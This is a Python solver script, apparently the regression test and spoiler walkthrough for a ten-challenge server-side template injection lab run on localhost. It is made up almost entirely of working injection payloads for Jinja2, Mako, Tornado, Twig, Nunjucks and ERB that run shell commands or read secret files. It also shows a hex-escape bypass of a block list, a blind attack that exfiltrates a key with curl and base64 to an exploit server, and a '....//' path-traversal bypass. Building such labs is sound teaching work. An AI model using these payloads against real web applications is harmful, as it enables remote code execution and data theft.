#!/usr/bin/env python3
"""Solves every challenge of the SSTI lab the intended way, over HTTP only.

    python3 labs/ssti/tests/solve.py                      # all ten
    python3 labs/ssti/tests/solve.py seating newsletter   # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import os
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "ssti"
APP = os.environ.get("SSTI_APP_URL", "http://127.0.0.1:8200")
EXPLOIT = os.environ.get("SSTI_EXPLOIT_URL", "http://localhost:8201")
URLS = [APP, EXPLOIT]

web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def key(tool):
    return "/srv/confetti/%s/secret.txt" % tool


def proof(tool, text):
    """What the tool prints for this text: (True, output) or (False, error)."""
    answer = web.post("/api/" + tool, {"text": text}).json()
    return bool(answer.get("ok")), answer.get("output") if answer.get("ok") else answer.get("error", "")


def printed(tool, text):
    ok, out = proof(tool, text)
    need(ok, "%s refused the template: %s" % (tool, out[:200]))
    return out


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[:160]))
    return found.pop()


# 1 ---------------------------------------------------------------------------------------
def greeting():
    """{{7*7}} prints 49: the name is part of the template. The settings are in its context."""
    need("Dear 49," in printed("greeting", "{{7*7}}"), "the name should be evaluated")
    return one_flag(printed("greeting", "{{ config }}"), "greeting")


# 2 ---------------------------------------------------------------------------------------
def thanks():
    """Jinja2 (7*'7' is 7777777). From a template object to os.popen."""
    need("7777777" in printed("thanks", "{{7*'7'}}"), "this should be Jinja2")
    ok, error = proof("thanks", "{{ nothing.here }}")
    need(not ok and "jinja2.exceptions.UndefinedError" in error, "the error should name the engine")
    return one_flag(printed("thanks", "{{ cycler.__init__.__globals__.os.popen('cat %s').read() }}" % key("thanks")), "thanks")


# 3 ---------------------------------------------------------------------------------------
def rsvp():
    """${7*7}: Mako. An expression is plain Python."""
    out = printed("rsvp", "{{7*7}} ${7*7}")
    need("{{7*7}}" in out and "49" in out, "curly braces should be left alone and the dollar form evaluated")
    ok, error = proof("rsvp", "${")
    need(not ok and "mako.exceptions" in error, "the error should name Mako")
    return one_flag(printed("rsvp", "${open('%s').read()}" % key("rsvp")), "rsvp")


# 4 ---------------------------------------------------------------------------------------
def countdown():
    """Tornado: {{ }} like Jinja2, but {% import os %} works and errors mention generated.py."""
    ok, error = proof("countdown", "{{")
    need(not ok and "generated.py" in error, "the error should give Tornado away")
    need(not proof("countdown", "{{ cycler }}")[0], "Jinja2's globals should not exist here")
    return one_flag(printed("countdown", "{%% import os %%}{{ os.popen('cat %s').read() }}" % key("countdown")), "countdown")


# 5 ---------------------------------------------------------------------------------------
def seating():
    """Twig: 7*'7' is 49, and the map filter calls any PHP function."""
    need("49" in printed("seating", "{{7*'7'}}"), "Twig multiplies the string as a number")
    ok, error = proof("seating", "{{")
    need(not ok and "Twig\\Error\\SyntaxError" in error, "the error should name Twig")
    return one_flag(printed("seating", "{{ ['cat %s']|map('system')|join }}" % key("seating")), "seating")


# 6 ---------------------------------------------------------------------------------------
def partypage():
    """Nunjucks: looks like Jinja2, runs on Node. The constructor of any function is Function."""
    need("49" in printed("partypage", "{{7*'7'}}"), "JavaScript multiplies the string as a number")
    ok, error = proof("partypage", "{{ cycler.__init__ }}{{")
    need(not ok and "(unknown path)" in error, "the error should look like Nunjucks")
    payload = "{{ range.constructor(\"return global.process.mainModule.require('child_process').execSync('cat %s')\")() }}" % key("partypage")
    return one_flag(printed("partypage", payload), "partypage")


# 7 ---------------------------------------------------------------------------------------
def labels():
    """ERB: <%= %> is Ruby."""
    out = printed("labels", "{{7*7}} <%= 7*7 %>")
    need("{{7*7}}" in out and "49" in out, "only the ERB tag should be evaluated")
    return one_flag(printed("labels", "<%%= File.read('%s') %%>" % key("labels")), "labels")


# 8 ---------------------------------------------------------------------------------------
def signature():
    """Jinja2 behind a block list: no dots, underscores or brackets. |attr and \\x escapes need none."""
    for text in ("{{ config }}", "{{ a.b }}", "{{ a['b'] }}", "{{ x__y }}", "{{ cycler.__init__.__globals__.os.popen('id').read() }}"):
        ok, error = proof("signature", text)
        need(not ok and "cannot contain" in error, "the block list should stop %r" % text)
    need("49" in printed("signature", "{{7*7}}"), "plain expressions should still be evaluated")
    payload = ("{{ lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('get')('\\x6fs')|attr('p\\x6fpen')"
               "('cat %s')|attr('read')() }}" % key("signature").replace(".", "\\x2e"))
    return one_flag(printed("signature", payload), "signature")


# 9 ---------------------------------------------------------------------------------------
def reminder():
    """Blind: the answer never changes. Time tells whether code runs, the exploit server receives the key."""
    quiet = printed("reminder", "{{ cycler.__init__.__globals__.os.popen('cat %s').read() }}" % key("reminder"))
    need("FLAG{" not in quiet and quiet == printed("reminder", "{{ this is broken"), "the reminder should always answer the same")
    started = time.monotonic()
    printed("reminder", "{{ cycler.__init__.__globals__.os.popen('sleep 2').read() }}")
    need(time.monotonic() - started > 1.8, "a sleep in the template should delay the answer")
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    command = 'curl -s "%s/leak?d=$(base64 -w0 %s)"' % (EXPLOIT, key("reminder"))
    printed("reminder", "{{ cycler.__init__.__globals__.os.popen('%s').read() }}" % command)
    try:
        for hit in server.get("/_/state.json").json()["hits"]:
            if hit["uri"].startswith("/leak?d="):
                return one_flag(base64.b64decode(urllib.parse.unquote(hit["uri"].split("=", 1)[1])).decode(), "reminder")
    finally:
        server.post("/_/clear", headers={"Accept": "application/json"})
    raise AssertionError("the key never arrived at the exploit server")


# 10 --------------------------------------------------------------------------------------
def newsletter():
    """A real sandbox: no way to the interpreter. But fmt.partial reads files, and its ../ filter runs once."""
    ok, error = proof("newsletter", "{{ ''.__class__.__mro__ }}")
    need(not ok and "SecurityError" in error, "the sandbox should refuse dunder attributes")
    need(not proof("newsletter", "{{ cycler.__init__.__globals__.os.popen('id').read() }}")[0], "the usual Jinja2 payload should fail")
    need("partial(name)" in printed("newsletter", "{{ fmt }}"), "printing fmt should list what it can do")
    ok, error = proof("newsletter", "{{ fmt.partial('../secret.txt') }}")
    need(not ok and "partials/secret.txt" in error, "one ../ should be stripped, and the error should show the path that was tried")
    need(not proof("newsletter", "{{ fmt.partial('%s') }}" % key("newsletter"))[0], "an absolute path should not work")
    return one_flag(printed("newsletter", "{{ fmt.partial('....//secret.txt') }}"), "newsletter")


CHALLENGES = [
    ("greeting", greeting), ("thanks", thanks), ("rsvp", rsvp), ("countdown", countdown), ("seating", seating),
    ("partypage", partypage), ("labels", labels), ("signature", signature), ("reminder", reminder), ("newsletter", newsletter),
]


# What must NOT work: code running in one tool must not read another tool's key.
def isolation():
    problems = []
    everything = "cat /srv/confetti/*/secret.txt /var/lib/websec/seed/* 2>&1"
    shells = {
        "thanks": "{{ cycler.__init__.__globals__.os.popen('%s').read() }}" % everything,
        "rsvp": "<%% import os %%>${os.popen('%s').read()}" % everything,
        "countdown": "{%% import os %%}{{ os.popen('%s').read() }}" % everything,
        "seating": "{{ ['%s']|map('system')|join }}" % everything,
        "partypage": "{{ range.constructor(\"return global.process.mainModule.require('child_process').execSync('%s; true')\")() }}" % everything,
        "labels": "<%%= `%s` %%>" % everything,
    }
    for tool, payload in shells.items():
        ok, out = proof(tool, payload)
        found = set(FLAG_RE.findall(out or ""))
        if not ok:
            problems.append("%s: the shell payload failed: %s" % (tool, (out or "")[:120]))
        elif len(found) != 1:
            problems.append("code running in %s can read %d keys instead of its own" % (tool, len(found)))
    ok, out = proof("newsletter", "{{ fmt.partial('....//....//thanks/secret.txt') }}")
    if ok and FLAG_RE.search(out or ""):
        problems.append("the newsletter's partial() can read the thank-you tool's key")
    if not os.environ.get("WEBSEC_HARNESS"):
        ok, out = proof("thanks", "{{ cycler.__init__.__globals__.os.popen('cat /run/websec/registry/*.json 2>&1').read() }}")
        if "hashes" in (out or ""):
            problems.append("a rendering service can read the hub's registry")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
